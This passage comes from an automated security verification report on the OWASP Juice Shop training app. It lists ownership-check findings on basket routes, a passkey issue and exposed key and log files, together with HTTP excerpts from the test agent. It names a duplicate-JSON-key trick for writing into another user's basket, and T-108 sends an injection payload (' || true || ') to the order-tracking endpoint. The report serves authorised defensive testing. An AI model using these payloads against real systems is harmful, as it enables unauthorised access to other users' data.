verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both
```

</details>

Cross-run key `routes/basket.ts|CWE-639` · files: `evidence/T-003-f1ff3d026318613f-poc.har`, `evidence/T-003-f1ff3d026318613f-missing-basket-ownership-checks-across-basket-routes-http…`, `evidence/T-003-f1ff3d026318613f-missing-basket-ownership-checks-across-basket-routes-http…`

##### 🟦 Location routes/coupon.ts:18 · variant-004

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2027-01-01 22:36 CET | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. Agent's assessment: The accepted plan requires writing the finding's marker into the basket's coupon field via PUT /rest/basket/:id/coupon/:coupon, then having another account overwrite it with second_marker.

- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id/coupon/:coupon` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The accepted plan requires writing the finding's marker into the basket's coupon field via PUT /rest/basket/:id/coupon/:coupon, then having another account overwrite it with second_marker.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id/coupon/:coupon

the agent said: "PUT /rest/basket/:id/coupon/:coupon updates any basket by id without checking ownership, allowing one account to alter another account's basket coupon."
```

</details>

Cross-run key `routes/basket.ts|CWE-639`

##### 🟦 Location routes/order.ts:35 · variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2027-01-01 22:39 CET | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. No proof: only account-2 sent requests; the comparison with another account is missing.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **6** | `GET /rest/basket/3` | account-2 | 200, 793 bytes |
| **7** | `POST /api/Products` | account-2 | 201, 276 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-003-34a34f1b0a7813b2-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Attempted to verify that account-1 could check out account-2's basket without ownership checks. Preparatory reads confirmed account-2's own basket (id 3) and identity, and a marker-carrying product was created, but the actual cross-account checkout write could not be completed: adding the marker to account-2's basket via BasketItems was outside this finding's allowed routes, and the checkout requ…
```

**Normal request · step 5** · `GET /rest/user/whoami` as account-2 → 200, 121 bytes

```text
Test agent: account-2 confirms its own identity (user id 3)
```

```http
GET /rest/user/whoami HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"user":{"id":3,"email":"bender@juice-sh.op","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg"}}
```

**Normal request · step 6** · `GET /rest/basket/3` as account-2 → 200, 793 bytes

```text
Test agent: account-2 reads its own basket (id 3) containing items
```

```http
GET /rest/basket/3 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":3,"coupon":null,"UserId":3,"createdAt":"2027-01-01T19:09:20.932Z","updatedAt":"2027-01-01T19:09:20.932Z","Products":[{"id":4,"name":"Raspberry Juice (1000ml)","description":"Made from blended Raspberry Pi, water and sugar.","price":4.99
```

**Control · step 7** · `POST /api/Products` as account-2 → 201, 276 bytes

```text
Test agent: account-2 creates a marker-carrying product (unrelated to basket ownership, preparatory only)
```

```http
POST /api/Products HTTP/1.1

{"name":"vrfc9537144 marker product","description":"vrfc9537144 marker product","price":5}

HTTP/1.1 201 Created
location: /api/Products/61
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":61,"name":"vrfc9537144 marker product","description":"vrfc9537144 marker product","price":5,"updatedAt":"2027-01-01T21:38:43.107Z","createdAt":"2027-01-01T21:38:43.107Z","deluxePrice":null,"image":null,"alternateImages":null,"deletedAt":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id/checkout` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 2.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-2 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id/checkout

the agent said: "account-1 can checkout account-2's basket by supplying its id in the path, emptying it and creating an order without ownership check."
```

</details>

Cross-run key `routes/basket.ts|CWE-639` · files: `evidence/T-003-34a34f1b0a7813b2-poc.har`, `evidence/T-003-34a34f1b0a7813b2-missing-basket-ownership-checks-across-basket-routes-http…`

##### 🟦 Location routes/order.ts:35 · variant-003

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2027-01-01 22:42 CET | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. No proof: only account-2 sent requests; the comparison with another account is missing.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **4** | `POST /api/Products` | account-2 | 201, 271 bytes |
| **5** | `GET /rest/basket/3` | account-2 | 200, 793 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-003-229334cd929e06ed-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 4, which is not an exact quote from its recorded answer; the excerpt of step 5, which is not an exact quote from its recorded answer.

```text
Test agent's account: Attempted to verify that account-1 could checkout account-2's basket via POST /rest/basket/:id/checkout, but the write controls blocked any request naming basket id 3 in the path, and no alternate evidenced route existed to create a fresh test basket for the proof. Only preparatory reads (product creation, basket read) were obtained.
```

**Normal request · step 4** · `POST /api/Products` as account-2 → 201, 271 bytes

```text
Test agent: account-2 creates a marked test product
```

```http
POST /api/Products HTTP/1.1

{"name":"vrf8b40afbf-basket-item","description":"vrf8b40afbf test product","price":5}

HTTP/1.1 201 Created
location: /api/Products/62
content-type: application/json; charset=utf-8
```

**Normal request · step 5** · `GET /rest/basket/3` as account-2 → 200, 793 bytes

```text
Test agent: account-2 reads its own basket (id 3)
```

```http
GET /rest/basket/3 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id/checkout` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 3.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-2 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id/checkout

the agent said: "Account-1 can checkout account-2's basket via POST /rest/basket/:id/checkout, emptying it and creating an order without ownership verification."
```

</details>

Cross-run key `routes/basket.ts|CWE-639` · files: `evidence/T-003-229334cd929e06ed-poc.har`, `evidence/T-003-229334cd929e06ed-missing-basket-ownership-checks-across-basket-routes-http…`

##### 🟦 Location server.ts:456

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2027-01-01 22:45 CET | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing.

- **Saved runtime verdict:** `inconclusive`, low confidence
- **Deviation:** the owner created its own test resource with POST /api/BasketItems, a route the assessment names for this resource outside this finding (VER-043).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 3 | `GET /rest/basket/2` | account-1 | 200, 793 bytes |
| 7 | `POST /api/BasketItems` | account-1 | 500, 1674 bytes |
| **9** | `POST /api/BasketItems` | account-1 | 200, 154 bytes |
| 10 | `GET /rest/basket/2` | account-1 | 200, 1387 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-003-a934f36dd2436fd0-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 9** (owner creates the record) · `POST /api/BasketItems` as account-1 → 200, 154 bytes

```http
POST /api/BasketItems HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"ProductId":1,"BasketId":2,"quantity":1,"marker":"vrf28ff177588531187"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":9,"ProductId":1,"BasketId":2,"quantity":1,"updatedAt":"2027-01-01T21:44:44.686Z","createdAt":"2027-01-01T21:44:44.686Z"}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/BasketItems/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-1 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/BasketItems/:id

the agent said: "PUT /api/BasketItems/:id lacks ownership check, allowing account-2 to modify account-1's basket item by id"
```

</details>

Cross-run key `routes/basket.ts|CWE-639` · files: `evidence/T-003-a934f36dd2436fd0-poc.har`, `evidence/T-003-a934f36dd2436fd0-missing-basket-ownership-checks-across-basket-routes-http…`

##### 🟦 Location server.ts:641

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2027-01-01 22:48 CET | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. No proof: only account-2 sent requests; the comparison with another account is missing.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **6** | `GET /rest/basket/3` | account-2 | 200, 793 bytes |
| **7** | `POST /api/BasketItems` | account-2 | 500, 1674 bytes |
| **9** | `POST /api/Products` | account-2 | 201, 259 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-003-2a5872d7896063b4-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 5** (owner reads its record) · `GET /rest/user/whoami` as account-2 → 200, 121 bytes

```http
GET /rest/user/whoami HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"user":{"id":3,"email":"bender@juice-sh.op","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg"}}
```

**Normal request · step 6** (owner reads its record) · `GET /rest/basket/3` as account-2 → 200, 793 bytes

```http
GET /rest/basket/3 HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 3
/data/UserId: 3
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 5
/status: "success"
/data/coupon: null
/data/createdAt: "2027-01-01T19:09:20.932Z"
```

**Normal request · step 7** (owner creates the record) · `POST /api/BasketItems` as account-2 → 500, 1674 bytes

```http
POST /api/BasketItems HTTP/1.1
authorization: ⟦[identity account-2]⟧
content-type: application/json

{"ProductId":4,"BasketId":3,"quantity":1,"marker":"vrfe9d3b8b592ac952e"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

Visible text: Error OWASP Juice Shop (Express ^4.22.1) 500 Error at Database.<anonymous> (/juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:185:27) at /juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:183:50 at new Promise (<anonymous>) at Query.run (/juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:183:12) at /juice-shop/node_modules/sequelize/lib/sequeli
[…] excerpt; full record in HAR
```

**Normal request · step 9** (owner creates the record) · `POST /api/Products` as account-2 → 201, 259 bytes

```http
POST /api/Products HTTP/1.1
authorization: ⟦[identity account-2]⟧
content-type: application/json

{"name":"vrfe9d3b8b5 test product","description":"vrfe9d3b8b5","price":5}

HTTP/1.1 201 Created
location: /api/Products/63
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":63,"name":"vrfe9d3b8b5 test product","description":"vrfe9d3b8b5","price":5,"updatedAt":"2027-01-01T21:47:58.790Z","createdAt":"2027-01-01T21:47:58.790Z","deluxePrice":null,"image":null,"alternateImages":null,"deletedAt":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id/checkout` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses. Request entries without a recorded response: 2.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-2 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id/checkout

the agent said: "The checkout handler at server.ts:641 loads a basket by id without verifying ownership, so account-1 can trigger checkout on account-2's basket."
```

</details>

Cross-run key `routes/basket.ts|CWE-639` · files: `evidence/T-003-2a5872d7896063b4-poc.har`, `evidence/T-003-2a5872d7896063b4-missing-basket-ownership-checks-across-basket-routes-http…`

##### 🟦 Location server.ts:642

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2027-01-01 22:51 CET | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. Agent's assessment: The finding's write (PUT /rest/basket/:id/coupon/:coupon) requires an existing basket id in the path, but per VER-014/VER-010 a write must not name an existing record in its path and must carry the finding's marker.

- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id/coupon/:coupon` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The finding's write (PUT /rest/basket/:id/coupon/:coupon) requires an existing basket id in the path, but per VER-014/VER-010 a write must not name an existing record in its path and must carry the finding's marker.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id/coupon/:coupon

the agent said: "Any authenticated user can apply a coupon to another user's basket via PUT /rest/basket/:id/coupon/:coupon since the handler lacks an ownership check."
```

</details>

Cross-run key `routes/basket.ts|CWE-639`

<a id="t-053"></a>
#### 🟦 T-053 · Basket item creation bypasses ownership check

**Confirmed in code** (AppSec Analyzer, static analysis) · 🟠 High, unchanged

**Review** Technical QA needs attention

Runtime test: no result. Agent's assessment: The finding requires sending a raw POST body to /api/BasketItems with a duplicated 'BasketId' JSON key (first=attacker's own basket to pass validation, last=victim's basket to be saved) to prove routes/basketItems.ts:42 uses the last value.

**Limits:** 2 of 2 locations tested. Undecided at `routes/basketItems.ts:42`, `routes/basketItems.ts:37`. The runtime test neither reproduced the weakness nor ruled it out.

[test details](#details-t-053)

##### 🟦 Location routes/basketItems.ts:42

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | clear | 2027-01-01 21:32 CET | [F-053](../assessment/appsec-assessment-juice-shop-standard.html#t-053) |

Runtime test: no result. Agent's assessment: The finding requires sending a raw POST body to /api/BasketItems with a duplicated 'BasketId' JSON key (first=attacker's own basket to pass validation, last=victim's basket to be saved) to prove routes/basketItems.ts:42 uses the last value.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 6 | `GET /api/BasketItems` | account-2 | 200, 1045 bytes |
| 8 | `GET /api/BasketItems` | account-1 | 200, 1045 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/BasketItems` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The finding requires sending a raw POST body to /api/BasketItems with a duplicated 'BasketId' JSON key (first=attacker's own basket to pass validation, last=victim's basket to be saved) to prove routes/basketItems.ts:42….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/BasketItems

the agent said: "POST /api/BasketItems saves the last duplicate BasketId, letting account-1 add an item into account-2's basket despite validating against account-1's own basket."
```

</details>

Cross-run key `routes/basketitems.ts|CWE-639` · files: `evidence/T-053-eca95bf5d8060f75-poc.har`, `evidence/T-053-eca95bf5d8060f75-basket-item-creation-bypasses-ownership-check-http-1.png`

##### 🟦 Location routes/basketItems.ts:37

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2027-01-01 22:54 CET | [F-053](../assessment/appsec-assessment-juice-shop-standard.html#t-053) |

Runtime test: no result. No proof: only account-2 sent requests; the comparison with another account is missing.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| 5 | `GET /api/BasketItems` | account-2 | 200, 1172 bytes |
| 10 | `GET /rest/basket/3` | account-2 | 200, 793 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/BasketItems` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-2 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/BasketItems

the agent said: "POST /api/BasketItems validates only the first duplicate BasketId key but saves the last one, letting account-1 create a basket item inside account-2's basket without owning it."
```

</details>

Cross-run key `routes/basketitems.ts|CWE-639` · files: `evidence/T-053-2a42eb38e2866d6c-poc.har`

<a id="t-035"></a>
#### 🟦 T-035 · Basket item update without ownership check — routes/basketItems.ts:68

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2027-01-01 21:35 CET | [F-035](../assessment/appsec-assessment-juice-shop-standard.html#t-035) |

Runtime test: no result. No proof: only account-2 sent requests; the comparison with another account is missing.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence
- **Deviation:** the owner created its own test resource with POST /api/BasketItems, a route the assessment names for this resource outside this finding (VER-043).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| 4 | `GET /rest/basket/3` | account-2 | 200, 793 bytes |
| **8** | `POST /api/BasketItems` | account-2 | 500, 1674 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-035-2859134133c0db89-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 8** (owner creates the record) · `POST /api/BasketItems` as account-2 → 500, 1674 bytes

```http
POST /api/BasketItems HTTP/1.1
authorization: ⟦[identity account-2]⟧
content-type: application/json

{"ProductId":4,"BasketId":3,"quantity":5,"marker":"vrf86318547"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

Visible text: Error OWASP Juice Shop (Express ^4.22.1) 500 Error at Database.<anonymous> (/juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:185:27) at /juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:183:50 at new Promise (<anonymous>) at Query.run (/juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:183:12) at /juice-shop/node_modules/sequelize/lib/sequeli
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/BasketItems/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 2.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-2 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/BasketItems/:id

the agent said: "PUT /api/BasketItems/:id updates an item by id only, without checking the item's basket belongs to the requester, so account-1 can modify account-2's basket item quantity."
```

</details>

Cross-run key `routes/basketitems.ts|CWE-639` · files: `evidence/T-035-2859134133c0db89-poc.har`, `evidence/T-035-2859134133c0db89-basket-item-update-without-ownership-check-http-1.png` · [test details](#details-t-035)

<a id="t-054"></a>
#### 🟦 T-054 · Passkey registration overwrites another user's — routes/passkey.ts:142

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2027-01-01 21:38 CET | [F-054](../assessment/appsec-assessment-juice-shop-standard.html#t-054) |

Runtime test: no result. Agent's assessment: The finding requires POSTing a valid WebAuthn attestation object to /rest/passkey/register-verify whose credential.id matches a victim's existing credentialID, produced by a real (or simulated) authenticator that performs the cryptographic….

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The finding requires POSTing a valid WebAuthn attestation object to /rest/passkey/register-verify whose credential.id matches a victim's existing credentialID, produced by a real (or simulated) authenticator that perfor….

Cross-run key `routes/passkey.ts|CWE-639` · [test details](#details-t-054)

<a id="t-044"></a>
#### 🟦 T-044 · Key and log directories served without filtering — routes/keyServer.ts:14

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-552 · access control | needs-attention | 2027-01-01 21:53 CET | [F-044](../assessment/appsec-assessment-juice-shop-standard.html#t-044) |

Runtime test: no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

**What the test showed:** Files accessible to outsiders not confirmed, although without a login, GET /encryptionkeys/jwt.pub returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 5, identical as compared in code (step 6).
- ✓ **Control:** random path next to it, without login: 404 (step 7), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-044; no rule was declared for the request.

Inconclusive: the access is shown, but the verdict is not a confirmation.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `GET /encryptionkeys/jwt.pub` | account-1 | 200, 248 bytes |
| **6** | `GET /encryptionkeys/jwt.pub` | anonymous | 200, 248 bytes |
| **7** | `GET /encryptionkeys/vrfcbd650b41ae738d1` | anonymous | 404, 1074 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-044-fcaf355a589aa0a4-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 5, whose answer is withheld or not kept; the excerpt of step 6, whose answer is withheld or not kept; the excerpt of step 7, whose answer is withheld or not kept.

```text
Test agent's account: An unauthenticated request to /encryptionkeys/jwt.pub returns the same 200 response as a signed-in account's request, while a random filename under the same route returns 404 — showing the route serves any named file in the encryptionkeys directory without requiring authentication.
```

**Normal request · step 5** · `GET /encryptionkeys/jwt.pub` as account-1 → 200, 248 bytes

```text
Test agent: Signed-in account requests the key file
```

```http
GET /encryptionkeys/jwt.pub HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 6** · `GET /encryptionkeys/jwt.pub` as anonymous → 200, 248 bytes

```text
Test agent: Same file requested with no credentials at all
```

```http
GET /encryptionkeys/jwt.pub HTTP/1.1

HTTP/1.1 200 OK

[binary body]
```

**Control · step 7** · `GET /encryptionkeys/vrfcbd650b41ae738d1` as anonymous → 404, 1074 bytes

```text
Test agent: Unauthenticated request to an unrelated random filename on same route
```

```http
GET /encryptionkeys/vrfcbd650b41ae738d1 HTTP/1.1

HTTP/1.1 404 Not Found

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/encryptionkeys/jwt.pub` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /encryptionkeys/jwt.pub
Responses  crafted 200, 248 B · 404, 1074 B

the agent said: "Key file jwt.pub is served without authentication, exposing key material to any caller."
```

</details>

Cross-run key `routes/keyserver.ts|CWE-552` · files: `evidence/T-044-fcaf355a589aa0a4-exchanges.json`, `evidence/T-044-fcaf355a589aa0a4-poc.har`, `evidence/T-044-fcaf355a589aa0a4-key-and-log-directories-served-without-filtering-http-1.p…`, `evidence/T-044-fcaf355a589aa0a4-key-and-log-directories-served-without-filtering-http-2.p…` · [test details](#details-t-044)

<a id="t-061"></a>
#### 🟦 T-061 · Log and encryption key files served without authentication — server.ts:306

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-862 · access control | needs-attention | 2027-01-01 21:54 CET | [F-061](../assessment/appsec-assessment-juice-shop-standard.html#t-061) |

Runtime test: no result. Model call failed: Claude CLI call failed: action_called_as_tool. A new run may get further.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 1 | `GET /support/logs/` | anonymous | 200, 8878 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Model call failed: Claude CLI call failed: action_called_as_tool.

Cross-run key `server.ts|CWE-862` · files: `evidence/T-061-poc.har`, `evidence/T-061-log-and-encryption-key-files-served-without-authentication-http-1.png` · [test details](#details-t-061)

<a id="t-108"></a>
#### 🟦 T-108 · Order tracking returns orders without caller binding — routes/trackOrder.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-639 · access control | clear | 2027-01-01 21:21 CET | [F-108](../assessment/appsec-assessment-juice-shop-standard.html#t-108) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: proof step 1 is not an answered http_request; the answered requests are steps 5-9.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 5 | `GET /rest/order-history/orders` | account-1 | 403, 39 bytes |
| 6 | `GET /rest/order-history` | account-1 | 200, 30 bytes |
| 7 | `GET /rest/order-history` | account-2 | 200, 30 bytes |
| **8** | `GET /rest/track-order/%27%20%7C%7C%20true%20%7C%7C%20%27` | account-1 | 200, 920 bytes |
| **9** | `GET /rest/track-order/%27%20%7C%7C%20true%20%7C%7C%20%27` | anonymous | 200, 920 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-108-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 8** (owner reads its record) · `GET /rest/track-order/%27%20%7C%7C%20true%20%7C%7C%20%27` as account-1 → 200, 920 bytes

```http
